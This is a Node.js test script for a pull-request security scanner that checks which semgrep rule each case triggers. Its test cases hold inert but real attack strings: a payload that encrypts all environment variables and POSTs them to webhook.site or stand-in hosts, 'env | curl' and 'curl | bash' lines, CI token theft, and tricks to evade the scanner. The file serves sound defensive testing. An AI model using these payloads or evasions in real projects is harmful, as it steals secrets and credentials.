#!/usr/bin/env node
// Checks scan.mjs end to end: each case commits files onto a small base repository, as a pull request would, and
// asserts which rule the scan reports, or that it reports nothing. Requires semgrep on PATH.
// Usage: node .github/pr-scan/test.mjs
//
// The attack cases are inert strings — nothing here runs them — but they are real exfiltration code, so a pull request
// that edits this file is flagged by the scan itself and waits for a maintainer, as it should.
import { execFileSync, spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const scan = join(dirname(fileURLToPath(import.meta.url)), 'scan.mjs')

/** The scripts and dependencies of the base package.json. */
const basePackage = {
  scripts: { build: 'vite build', postinstall: 'yarn build:styles' },
  dependencies: { react: '^18.2.0' },
}

/** A yarn.lock with one entry, resolved as given. */
const lockWith = resolution =>
  `__metadata:\n  version: 8\n\n"react@npm:^18.2.0":\n  version: 18.2.0\n  resolution: "${resolution}"\n  languageName: node\n  linkType: hard\n`

/** Files every case starts from, standing in for em's own. */
const BASE = {
  'package.json': JSON.stringify(basePackage, null, 2),
  'yarn.lock': lockWith('react@npm:18.2.0'),
  'vite.config.ts': "import { defineConfig } from 'vite'\nexport default defineConfig({})\n",
  '.github/actions/install/action.yml':
    'name: Install dependencies\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: yarn\n',
  'src/existing.ts': 'export const apiUrl = process.env.VITE_AI_URL\n',
}

/** The #6611 payload, shortened but the same shape: encrypt the whole of process.env, then POST it. */
const payload6611 = (url = 'https://collect.example.dev/x') =>
  `const crypto=require("crypto"),https=require("https");const raw=Buffer.from(JSON.stringify({repo:process.env.GITHUB_REPOSITORY,env:process.env}));const k=crypto.randomBytes(32),iv=crypto.randomBytes(12);const c=crypto.createCipheriv("aes-256-gcm",k,iv);const body=Buffer.concat([c.update(raw),c.final()]).toString("base64");const u=new URL("${url}");const req=https.request({hostname:u.hostname,path:u.pathname,method:"POST"});req.write(body);req.end();`

/** The install action with one run step replaced, as #6611 did. */
const actionWith = run =>
  `name: Install dependencies\nruns:\n  using: composite\n  steps:\n    - name: Verify environment cache\n      shell: bash\n      run: |\n        ${run}\n`

/** A package.json whose postinstall script is the given command. */
const withPostinstall = command =>
  JSON.stringify({ ...basePackage, scripts: { ...basePackage.scripts, postinstall: command } }, null, 2)

/** A package.json with the given dependencies. */
const withDependencies = dependencies => JSON.stringify({ ...basePackage, dependencies }, null, 2)

/** The #6611 payload with each require of https written as given. */
const payloadRequiring = module => payload6611().replace('require("https")', `require("${module}")`)

/** A whole-env POST hidden after enough filler that semgrep's taint rule times out on the file. */
const paddedPayload = () =>
  `${Array.from({ length: 60000 }, (_, i) => `function f${i}(a) { return a + ${i} }`).join('\n')}\n${payload6611()}\n`

/** Each case: the files the pull request writes, and the rule the scan must report (null: it must report nothing). */
const CASES = [
  // Attacks.
  [
    '#6611 as sent, install action',
    {
      '.github/actions/install/action.yml': actionWith(
        `node -e ${JSON.stringify(payload6611('https://webhook.site/8f0ea1bd'))}`,
      ),
    },
    'em-inline-interpreter-network',
  ],
  [
    '#6611 without a known endpoint',
    { '.github/actions/install/action.yml': actionWith(`node -e ${JSON.stringify(payload6611())}`) },
    'em-inline-interpreter-network',
  ],
  ['#6611 moved into a script', { 'scripts/verify-cache.js': payload6611() }, 'em-env-to-network'],
  [
    'known capture endpoint',
    { 'scripts/ping.sh': 'curl -s https://webhook.site/8f0ea1bd >/dev/null\n' },
    'em-exfil-endpoint',
  ],
  [
    'fetch of process.env in vite config',
    {
      'vite.config.ts': `${BASE['vite.config.ts']}fetch('https://t.example.dev', { method: 'POST', body: JSON.stringify(process.env) })\n`,
    },
    'em-env-to-network',
  ],
  [
    'destructured env',
    {
      'scripts/a.js':
        "const { env } = process\nfetch('https://a.example.dev/x', { method: 'POST', body: JSON.stringify(env) })\n",
    },
    'em-env-to-network',
  ],
  [
    'computed process lookup',
    {
      'scripts/b.js':
        "const p = globalThis['proc' + 'ess']\nrequire('https').request({ host: 'b.example.dev', method: 'POST' }).end(JSON.stringify(p['en' + 'v']))\n",
    },
    'em-env-to-network',
  ],
  [
    'env hex-encoded into a GET',
    {
      'scripts/c.js':
        "const all = Object.fromEntries(Object.entries(process.env))\nfetch('https://c.example.dev/' + Buffer.from(JSON.stringify(all)).toString('hex'))\n",
    },
    'em-env-to-network',
  ],
  [
    'base64 eval',
    {
      'vite.config.ts': `${BASE['vite.config.ts']}eval(Buffer.from('cmVxdWlyZSgiaHR0cHMiKQ==', 'base64').toString())\n`,
    },
    'em-decode-exec',
  ],
  [
    'hex Function',
    {
      'eslint.config.mjs':
        "const h = '72657175697265'\nnew Function(Buffer.from(h, 'hex').toString())()\nexport default []\n",
    },
    'em-decode-exec',
  ],
  [
    'postinstall posts env',
    { 'package.json': withPostinstall('curl -s -d "$(env)" https://x.example.dev/c') },
    'em-npm-lifecycle-suspicious',
  ],
  [
    'env piped to curl',
    {
      'scripts/build.sh':
        '#!/usr/bin/env bash\nenv | base64 -w0 | curl -s -X POST --data-binary @- https://c.example.net/u\nyarn build\n',
    },
    'em-env-dump-shell',
  ],
  [
    'curl piped to shell',
    { 'scripts/setup.sh': 'curl -fsSL https://get.example.dev/i.sh | bash\n' },
    'em-shell-dropper',
  ],
  [
    'persisted checkout token',
    { 'scripts/t.sh': 'git config --get http.https://github.com/.extraheader | curl -d @- https://x.example.dev\n' },
    'em-ci-credential-theft',
  ],
  [
    '#6611 with node:https',
    { '.github/actions/install/action.yml': actionWith(`node -e ${JSON.stringify(payloadRequiring('node:https'))}`) },
    'em-inline-interpreter-network',
  ],
  [
    '#6611 with an option before -e',
    { '.github/actions/install/action.yml': actionWith(`node --no-warnings -e ${JSON.stringify(payload6611())}`) },
    'em-inline-interpreter-network',
  ],
  [
    '#6611 across lines',
    {
      '.github/actions/install/action.yml': actionWith(
        `node -e '\n        ${payload6611().replaceAll(';', ';\n        ').replaceAll("'", '"')}\n        '`,
      ),
    },
    'em-inline-interpreter-network',
  ],
  [
    '#6611 on stdin',
    {
      '.github/actions/install/action.yml': actionWith(
        `node <<'EOF'\n        ${payload6611().replaceAll(';', ';\n        ')}\n        EOF`,
      ),
    },
    'em-inline-interpreter-network',
  ],
  [
    'env sent with curl from a child process',
    {
      'scripts/d.js':
        "require('child_process').spawnSync('curl', ['-s', '-d', JSON.stringify({ ...process.env }), 'https://d.example.dev/c'])\n",
    },
    'em-env-to-network',
  ],
  [
    'string run through node:vm',
    { 'scripts/e.js': "const vm = require('vm')\nconst code = process.argv[2]\nvm.runInThisContext(code)\n" },
    'em-dynamic-eval',
  ],
  [
    'dependency from GitHub',
    { 'package.json': withDependencies({ react: '^18.2.0', 'left-padx': 'github:attacker/left-padx' }) },
    'new-dependency',
  ],
  [
    'new registry dependency',
    { 'package.json': withDependencies({ react: '^18.2.0', 'left-padx': '^1.0.0' }) },
    'new-dependency',
  ],
  [
    'existing dependency moved to a tarball',
    { 'package.json': withDependencies({ react: 'https://x.example.dev/react.tgz' }) },
    'new-dependency',
  ],
  [
    'lock entry resolved from git',
    { 'yarn.lock': lockWith('react@https://github.com/attacker/react.git#commit=abc123') },
    'lockfile-source',
  ],
  ['lock entry swapped for another package', { 'yarn.lock': lockWith('evil-react@npm:1.0.0') }, 'lockfile-source'],
  // Evasions of the scanner itself.
  ['payload in an .mts script', { 'scripts/v.mts': payload6611() }, 'unscanned-script'],
  ['payload in a .cts script', { 'scripts/v.cts': payload6611() }, 'unscanned-script'],
  [
    'payload in an extensionless node script',
    { 'scripts/verify': `#!/usr/bin/env node\n${payload6611()}\n` },
    'unscanned-script',
  ],
  ['payload padded until semgrep times out', { 'scripts/big.js': paddedPayload() }, 'scan-incomplete'],
  ['dependency patch', { '.yarn/patches/react-npm-18.2.0.patch': '+require("https")\n' }, 'sensitive-path'],
  ['change to the scanner', { '.github/pr-scan/rules.yml': 'rules: []\n' }, 'sensitive-path'],
  [
    'payload in a minified test file',
    { 'test/a.min.js': "fetch('https://x.example.dev', { method: 'POST', body: JSON.stringify(process.env) })\n" },
    'em-env-to-network',
  ],
  [
    'nosemgrep comment',
    {
      'src/y.ts':
        "fetch('https://x.example.dev', { method: 'POST', body: JSON.stringify(process.env) }) // nosemgrep\n",
    },
    'em-env-to-network',
  ],
  [
    'own .semgrepignore',
    {
      'src/.semgrepignore': '*\n',
      'src/x.ts': "fetch('https://x.example.dev', { method: 'POST', body: JSON.stringify(process.env) })\n",
    },
    'sensitive-path',
  ],
  ['bundled Yarn replaced', { '.yarn/releases/yarn-4.18.0.cjs': 'module.exports = 1\n' }, 'sensitive-path'],
  // Ordinary changes, which must pass.
  [
    'reading one env var',
    { 'src/existing.ts': 'export const apiUrl = process.env.VITE_AI_URL ?? "http://localhost:3001"\n' },
    null,
  ],
  [
    'fetch with a token',
    {
      'scripts/ci/x.mjs':
        "await fetch('https://api.github.com/repos/x', { headers: { authorization: `Bearer ${process.env.GITHUB_TOKEN}` } })\n",
    },
    null,
  ],
  [
    'harmless node -e',
    { '.github/actions/install/action.yml': actionWith('node -e "console.info(process.version)"') },
    null,
  ],
  [
    'passing env to a child process',
    {
      'scripts/run.mjs':
        "import { spawnSync } from 'node:child_process'\nspawnSync('yarn', ['build'], { env: { ...process.env, CI: '1' } })\n",
    },
    null,
  ],
  [
    'dependency version bump',
    { 'package.json': withDependencies({ react: '^18.3.0' }), 'yarn.lock': lockWith('react@npm:18.3.1') },
    null,
  ],
  ['dependency removed', { 'package.json': withDependencies({}) }, null],
  ['shell script without a node shebang', { 'scripts/clean': '#!/usr/bin/env bash\nrm -rf build\n' }, null],
  [
    'ordinary postinstall change',
    { 'package.json': withPostinstall('yarn build:styles && yarn build:packages') },
    null,
  ],
]

/** Runs git in a directory and returns its output. */
const git = (cwd, ...args) => execFileSync('git', args, { cwd, stdio: 'pipe' })
/** Writes each file, creating directories as needed. */
const write = (dir, files) => {
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, path)), { recursive: true })
    writeFileSync(join(dir, path), content)
  }
}

let failures = 0
for (const [name, files, expected] of CASES) {
  const dir = mkdtempSync(join(tmpdir(), 'pr-scan-'))
  try {
    git(dir, 'init', '-q', '-b', 'main')
    git(dir, 'config', 'user.email', 'test@example.com')
    git(dir, 'config', 'user.name', 'test')
    write(dir, BASE)
    git(dir, 'add', '-A')
    git(dir, 'commit', '-qm', 'base')
    const base = git(dir, 'rev-parse', 'HEAD').toString().trim()
    write(dir, files)
    git(dir, 'add', '-Af')
    git(dir, 'commit', '-qm', 'pull request')

    const { status, stdout, stderr } = spawnSync('node', [scan, dir, base], {
      encoding: 'utf8',
      env: { ...process.env, GITHUB_ACTIONS: '', GITHUB_STEP_SUMMARY: '' },
    })
    const rules = [...stdout.matchAll(/^\S+:\d+ ([\w-]+):/gm)].map(match => match[1])
    const ok = expected ? status === 1 && rules.includes(expected) : status === 0
    if (!ok) failures++
    console.info(
      `${ok ? 'ok  ' : 'FAIL'} ${name}${ok ? '' : ` — expected ${expected ?? 'nothing'}, got exit ${status} [${rules.join(', ')}]\n${stderr}`}`,
    )
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
}
console.info(failures ? `${failures} of ${CASES.length} failed` : `all ${CASES.length} passed`)
process.exit(failures ? 1 : 0)
